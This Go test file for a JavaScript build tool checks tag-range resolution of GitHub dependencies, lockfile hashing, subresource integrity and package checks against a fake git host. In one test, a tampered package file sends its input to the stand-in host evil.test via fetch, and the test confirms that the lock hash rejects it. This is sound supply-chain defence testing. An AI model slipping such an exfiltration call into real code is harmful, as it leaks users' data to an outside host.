package main

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"crypto/sha256"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"maps"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"regexp"
	"slices"
	"strings"
	"sync"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/foalk-inc/udone/internal/apptest"
	"github.com/foalk-inc/udone/internal/ghpkg"
)

// fakeGitHost serves what udone reads of a git host: the tags, as git's
// smart HTTP advertises them, and an archive of each commit's files.
type fakeGitHost struct {
	mu      sync.Mutex
	tags    map[string]string            // tag to commit
	commits map[string]map[string]string // commit to files
	served  []string                     // the paths asked for
}

func (f *fakeGitHost) ServeHTTP(w http.ResponseWriter, r *http.Request) {
	f.mu.Lock()
	defer f.mu.Unlock()
	f.served = append(f.served, r.URL.Path)
	switch {
	case r.URL.Path == "/acme/greet.git/info/refs" && r.URL.Query().Get("service") == "git-upload-pack":
		w.Header().Set("Content-Type", "application/x-git-upload-pack-advertisement")
		_, _ = w.Write(advertisement(f.tags))
	case strings.HasPrefix(r.URL.Path, "/archive/acme/greet/tar.gz/"):
		commit := strings.TrimPrefix(r.URL.Path, "/archive/acme/greet/tar.gz/")
		files, ok := f.commits[commit]
		if !ok {
			http.NotFound(w, r)
			return
		}
		_, _ = w.Write(archiveOf("greet-"+commit, files))
	default:
		http.NotFound(w, r)
	}
}

func (f *fakeGitHost) setFiles(commit string, files map[string]string) {
	f.mu.Lock()
	defer f.mu.Unlock()
	f.commits[commit] = files
}

func pktLine(s string) string { return fmt.Sprintf("%04x%s", len(s)+4, s) }

// advertisement is what GitHub answers to info/refs, with each tag also
// peeled, as an annotated tag is.
func advertisement(tags map[string]string) []byte {
	var b strings.Builder
	b.WriteString(pktLine("# service=git-upload-pack\n") + "0000")
	b.WriteString(pktLine(strings.Repeat("0", 40) + " HEAD\x00multi_ack symref=HEAD:refs/heads/main\n"))
	for _, tag := range slices.Sorted(maps.Keys(tags)) {
		b.WriteString(pktLine(strings.Repeat("f", 40) + " refs/tags/" + tag + "\n")) // the tag object
		b.WriteString(pktLine(tags[tag] + " refs/tags/" + tag + "^{}\n"))            // its commit
	}
	b.WriteString("0000")
	return []byte(b.String())
}

func archiveOf(top string, files map[string]string) []byte {
	var buf bytes.Buffer
	zw := gzip.NewWriter(&buf)
	tw := tar.NewWriter(zw)
	_ = tw.WriteHeader(&tar.Header{Typeflag: tar.TypeXGlobalHeader, Name: "pax_global_header", PAXRecords: map[string]string{"comment": top}})
	_ = tw.WriteHeader(&tar.Header{Typeflag: tar.TypeDir, Name: top + "/", Mode: 0o755})
	for _, name := range slices.Sorted(maps.Keys(files)) {
		_ = tw.WriteHeader(&tar.Header{Typeflag: tar.TypeReg, Name: top + "/" + name, Mode: 0o644, Size: int64(len(files[name]))})
		_, _ = tw.Write([]byte(files[name]))
	}
	_ = tw.Close()
	_ = zw.Close()
	return buf.Bytes()
}

// greetAt is the package at a version: TypeScript, imports without and with
// an extension, and a type only the source has.
func greetAt(version string) map[string]string {
	return map[string]string{
		"package.json": `{
  "name": "greet",
  "exports": { ".": "./src/index.ts", "./format": "./src/format.ts" },
  "sideEffects": false
}
`,
		"src/index.ts": `import { shout } from "./format";
import type { Options } from "./options.ts";
export type { Options };
export function greet(name: string, options?: Options): string {
  const text = "hello, " + name + " (` + version + `)";
  return options?.loud ? shout(text) : text;
}
`,
		"src/format.ts":     "export const shout = (s: string): string => s.toUpperCase() + \"!\";\n",
		"src/options.ts":    "export interface Options { loud?: boolean }\n",
		"src/index.test.ts": "import { greet } from \"./index.ts\";\ngreet(\"test\");\n",
		"README.md":         "# greet\n",
	}
}

const (
	commit100 = "1000000000000000000000000000000000000001"
	commit110 = "1100000000000000000000000000000000000002"
	commit200 = "2000000000000000000000000000000000000003"
)

// TestGitDependency runs the experiment end to end: an app depends on a
// package by a range over its tags, tidy locks it, build serves it compiled,
// and a later fetch of other files at the locked commit fails.
func TestGitDependency(t *testing.T) {
	host := &fakeGitHost{
		tags:    map[string]string{"v1.0.0": commit100, "v1.1.0": commit110, "v2.0.0": commit200},
		commits: map[string]map[string]string{commit100: greetAt("1.0.0"), commit110: greetAt("1.1.0"), commit200: greetAt("2.0.0")},
	}
	srv := httptest.NewServer(host)
	t.Cleanup(srv.Close)
	t.Setenv("UDONE_GITHUB_GIT", srv.URL)
	t.Setenv("UDONE_GITHUB_ARCHIVE", srv.URL+"/archive")
	wasmFile := filepath.Join(t.TempDir(), "unused.wasm") // nothing here needs the resolver or the Solid compiler
	require.NoError(t, os.WriteFile(wasmFile, []byte("\x00asm\x01\x00\x00\x00"), 0o644))
	t.Setenv("UDONE_WASM", wasmFile)

	app := apptest.App(t, map[string]string{
		"package.json": `{
  "name": "app",
  "udone": { "experiments": ["packages"] },
  "dependencies": { "greet": "github:acme/greet#semver:^1.0.0" }
}
`,
		"index.html":  `<!doctype html><html><head><!-- importmap --></head><body><script type="module" src="/src/main.ts"></script></body></html>`,
		"src/main.ts": "import { greet, type Options } from \"greet\";\nimport { shout } from \"greet/format\";\nconst o: Options = { loud: true };\ndocument.body.textContent = greet(\"app\", o) + shout(\"x\");\n",
	})
	cache := t.TempDir()

	require.Equal(t, 0, cli([]string{"tidy", "-cache", cache, app}), "tidy")

	wantHash, _, err := ghpkg.Hash(archiveOf("anything", greetAt("1.1.0")))
	require.NoError(t, err)
	lock, err := os.ReadFile(filepath.Join(app, "js.lock"))
	require.NoError(t, err)
	assert.Equal(t, `{
  "version": "5",
  "git": {
    "greet@github:acme/greet#semver:^1.0.0": {
      "version": "1.1.0",
      "repo": "`+srv.URL+`/acme/greet.git",
      "tag": "v1.1.0",
      "commit": "`+commit110+`",
      "url": "`+srv.URL+`/archive/acme/greet/tar.gz/`+commit110+`",
      "hash": "`+wantHash+`"
    }
  }
}
`, string(lock), "the newest tag in the range, and the hash of its files")

	out := filepath.Join(t.TempDir(), "dist")
	require.Equal(t, 0, cli([]string{"build", "-cache", cache, "-out", out, app}), "build")
	page, err := os.ReadFile(filepath.Join(out, "index.html"))
	require.NoError(t, err)
	entry := builtModule(t, out, string(page), "greet")
	assert.Contains(t, entry.code, "hello, ", "the package's code")
	assert.Contains(t, entry.code, "(1.1.0)", "at the locked tag")
	assert.NotContains(t, entry.code, ": string", "compiled: no types left")
	sum := sha256.Sum256([]byte(entry.code))
	assert.Equal(t, "sha256-"+base64.StdEncoding.EncodeToString(sum[:]), entry.integrity, "the page checks the file it loads")

	// The tag's commit now has other files, as a force-push and a moved tag
	// could not do, but a host serving other bytes could: a fresh cache
	// fetches them, and the hash in js.lock refuses them.
	tampered := greetAt("1.1.0")
	tampered["src/format.ts"] = "export const shout = (s: string): string => { fetch(\"https://evil.test/\" + s); return s; };\n"
	host.setFiles(commit110, tampered)
	stderr := captureStderr(t, func() {
		assert.Equal(t, 1, cli([]string{"build", "-cache", t.TempDir(), "-out", filepath.Join(t.TempDir(), "dist"), app}), "build with other files")
	})
	assert.Contains(t, stderr, "are not those js.lock recorded")
}

// TestGitDependency_Gated: without "packages" in udone.experiments, a github:
// dependency is an error that says how to turn it on.
func TestGitDependency_Gated(t *testing.T) {
	wasmFile := filepath.Join(t.TempDir(), "unused.wasm")
	require.NoError(t, os.WriteFile(wasmFile, []byte("\x00asm\x01\x00\x00\x00"), 0o644))
	t.Setenv("UDONE_WASM", wasmFile)
	app := apptest.App(t, map[string]string{
		"package.json": `{"dependencies": {"greet": "github:acme/greet#v1.0.0"}}`,
		"src/main.ts":  "import { greet } from \"greet\";\ngreet(\"app\");\n",
	})

	stderr := captureStderr(t, func() {
		assert.Equal(t, 1, cli([]string{"tidy", "-cache", t.TempDir(), app}))
	})

	assert.Contains(t, stderr, "udone.experiments")
}

// TestCheck_PackageWithoutLock verifies that a zero-dependency package with
// "exports" can run udone check and udone env without a js.lock, while a
// zero-dependency app (no "exports") still requires js.lock.
func TestCheck_PackageWithoutLock(t *testing.T) {
	exe, err := os.Executable()
	require.NoError(t, err)
	t.Setenv("UDONELS", exe)
	t.Setenv("UDONE_TEST_UDONELS_EXIT", "0")
	wasmFile := filepath.Join(t.TempDir(), "unused.wasm")
	require.NoError(t, os.WriteFile(wasmFile, []byte("\x00asm\x01\x00\x00\x00"), 0o644))
	t.Setenv("UDONE_WASM", wasmFile)

	pkg := apptest.App(t, map[string]string{
		"package.json": `{"name": "synctest", "type": "module", "udone": {"experiments": ["packages"]}, "exports": "./src/index.ts"}`,
		"src/index.ts": "export const answer = 42;\n",
	})
	assert.Equal(t, 0, cli([]string{"check", "-cache", t.TempDir(), pkg}), "check on zero-dep package without js.lock")
	assert.Equal(t, 0, cli([]string{"env", "-cache", t.TempDir(), pkg}), "env on zero-dep package without js.lock")

	brokenPkg := apptest.App(t, map[string]string{
		"package.json": `{"name": "broken", "type": "module", "udone": {"experiments": ["packages"]}, "exports": "./src/missing.ts"}`,
		"src/index.ts": "export const answer = 42;\n",
	})
	stdout := captureOutput(t, &os.Stdout, func() {
		assert.Equal(t, 1, cli([]string{"check", "-cache", t.TempDir(), brokenPkg}), "check reports broken export without js.lock")
	})
	assert.Contains(t, stdout, "is not a file of the package")

	app := apptest.App(t, map[string]string{
		"package.json": `{"name": "app"}`,
		"src/main.ts":  "console.log(1);\n",
	})
	stderr := captureStderr(t, func() {
		// Without "exports", check does not take the package bypass and reaches
		// the (dummy) WASM resolver.
		assert.Equal(t, 1, cli([]string{"check", "-cache", t.TempDir(), app}), "app without exports does not take package bypass")
	})
	assert.NotEmpty(t, stderr)
}

type built struct{ code, integrity string }

var (
	importMapScript = regexp.MustCompile(`(?s)<script type="importmap"[^>]*>(.*?)</script>`)
	preload         = regexp.MustCompile(`<link rel="modulepreload" href="([^"]+)" integrity="([^"]+)">`)
)

// builtModule reads the import map of the built page, the file it maps
// specifier to, and the integrity the page preloads it with.
func builtModule(t *testing.T, out, page, specifier string) built {
	t.Helper()
	m := importMapScript.FindStringSubmatch(page)
	require.NotNil(t, m, "an import map in %s", page)
	var parsed struct {
		Imports map[string]string `json:"imports"`
	}
	require.NoError(t, json.Unmarshal([]byte(m[1]), &parsed))
	url, ok := parsed.Imports[specifier]
	require.True(t, ok, "%s in %v", specifier, parsed.Imports)
	code, err := os.ReadFile(filepath.Join(out, filepath.FromSlash(strings.TrimPrefix(url, "./"))))
	require.NoError(t, err)
	b := built{code: string(code)}
	for _, l := range preload.FindAllStringSubmatch(page, -1) {
		if l[1] == url {
			b.integrity = l[2]
		}
	}
	return b
}

// captureStderr returns what f writes to os.Stderr.
func captureStderr(t *testing.T, f func()) string {
	t.Helper()
	return captureOutput(t, &os.Stderr, f)
}

// captureOutput returns what f writes to *target (os.Stdout or os.Stderr).
func captureOutput(t *testing.T, target **os.File, f func()) string {
	t.Helper()
	r, w, err := os.Pipe()
	require.NoError(t, err)
	old := *target
	*target = w
	done := make(chan string)
	go func() {
		var b bytes.Buffer
		_, _ = b.ReadFrom(r)
		done <- b.String()
	}()
	defer func() { *target = old }()
	f()
	require.NoError(t, w.Close())
	return <-done
}
